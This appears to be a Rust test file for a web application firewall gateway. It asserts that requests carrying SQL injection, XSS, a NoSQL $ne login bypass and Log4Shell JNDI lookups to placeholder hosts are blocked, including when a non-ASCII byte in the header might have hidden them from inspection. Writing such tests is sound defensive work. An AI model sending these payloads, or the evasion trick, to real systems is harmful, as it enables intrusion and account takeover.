//! Attacks in the query, body and headers, also behind bytes outside visible ASCII.

use std::net::SocketAddr;

use hyper::StatusCode;

use crate::harness::{send, start_gateway};

#[tokio::test]
async fn waf_blocks_attacks_in_query_body_and_headers() {
    let gw = start_gateway("").await;
    let r = send(
        gw.addr,
        "GET",
        "/search?q=%27%20OR%20%271%27%3D%271",
        &[],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body.contains("blocked"));
    let r = send(
        gw.addr,
        "POST",
        "/comment",
        &[("content-type", "application/x-www-form-urlencoded")],
        "text=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = send(
        gw.addr,
        "GET",
        "/",
        &[("x-api-version", "${jndi:ldap://evil.example/a}")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = send(
        gw.addr,
        "POST",
        "/api/login",
        &[("content-type", "application/json")],
        r#"{"user": "admin", "password": {"$ne": null}}"#,
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    // a clean JSON body still passes
    let r = send(
        gw.addr,
        "POST",
        "/api/login",
        &[("content-type", "application/json")],
        r#"{"user":"ann","password":"it's me; really"}"#,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
}

/// The status of a request written byte for byte (hyper's client refuses to send a header
/// value outside visible ASCII; a real client is free to).
async fn status_of_bytes(addr: SocketAddr, request: &[u8]) -> u16 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut s = tokio::net::TcpStream::connect(addr).await.unwrap();
    s.write_all(request).await.unwrap();
    let mut buf = Vec::new();
    s.read_to_end(&mut buf).await.unwrap();
    let head = String::from_utf8_lossy(&buf);
    head.split(' ')
        .nth(1)
        .and_then(|c| c.parse().ok())
        .unwrap_or_else(|| panic!("{head}"))
}

/// Found by the OWASP CRS tests run through go-ftw (941110-8): a header whose value held
/// one byte outside visible ASCII was left out of WAF inspection altogether.
#[tokio::test]
async fn a_non_ascii_byte_does_not_hide_a_header_from_the_waf() {
    let gw = start_gateway("[bans]\nenabled = false\n").await;
    let get = |headers: &[u8]| {
        let mut r = b"GET /shop HTTP/1.1\r\nHost: x\r\nConnection: close\r\n".to_vec();
        r.extend_from_slice(headers);
        r.extend_from_slice(b"\r\n");
        r
    };
    // names and words in other languages are not attacks (asked first, from an address
    // of its own: the blocks below are the attacker's)
    let benign = get(
        "X-Forwarded-For: 203.0.113.77\r\nCookie: name=Zo\u{eb}; city=K\u{f6}ln\r\nUser-Agent: Mozilla/5.0 (\u{4e2d}\u{6587})\r\n"
            .as_bytes(),
    );
    assert_eq!(status_of_bytes(gw.addr, &benign).await, 200);
    // the attacks alone are blocked ...
    let xss = b"Cookie: a=<script>alert(1)</script>";
    let jndi = b"User-Agent: ${jndi:ldap://x.example/a}";
    for attack in [&xss[..], &jndi[..]] {
        let r = get(&[attack, b"\r\n"].concat());
        assert_eq!(status_of_bytes(gw.addr, &r).await, 403);
    }
    // ... and still are with UTF-8 (a fullwidth `<`, an `e` acute), a Latin-1 byte or a
    // byte that is no UTF-8 at all in the same header
    for tail in [
        "; b=\u{ff1c}".as_bytes(),
        "\u{e9}".as_bytes(),
        b"\xe9",
        b"\xff\xfe",
    ] {
        for attack in [&xss[..], &jndi[..]] {
            let r = get(&[attack, tail, b"\r\n"].concat());
            assert_eq!(
                status_of_bytes(gw.addr, &r).await,
                403,
                "{:?} + {tail:?}",
                String::from_utf8_lossy(attack)
            );
        }
    }
    // a body is still read as its type says when the type carries such a byte
    let body = br#"{"q":"<script>alert(1)</script>"}"#;
    let mut post = format!(
        "POST /api HTTP/1.1\r\nHost: x\r\nConnection: close\r\nContent-Length: {}\r\nContent-Type: application/json; note=",
        body.len()
    )
    .into_bytes();
    post.extend_from_slice(b"\xe9\r\n\r\n");
    post.extend_from_slice(body);
    assert_eq!(status_of_bytes(gw.addr, &post).await, 403);
}
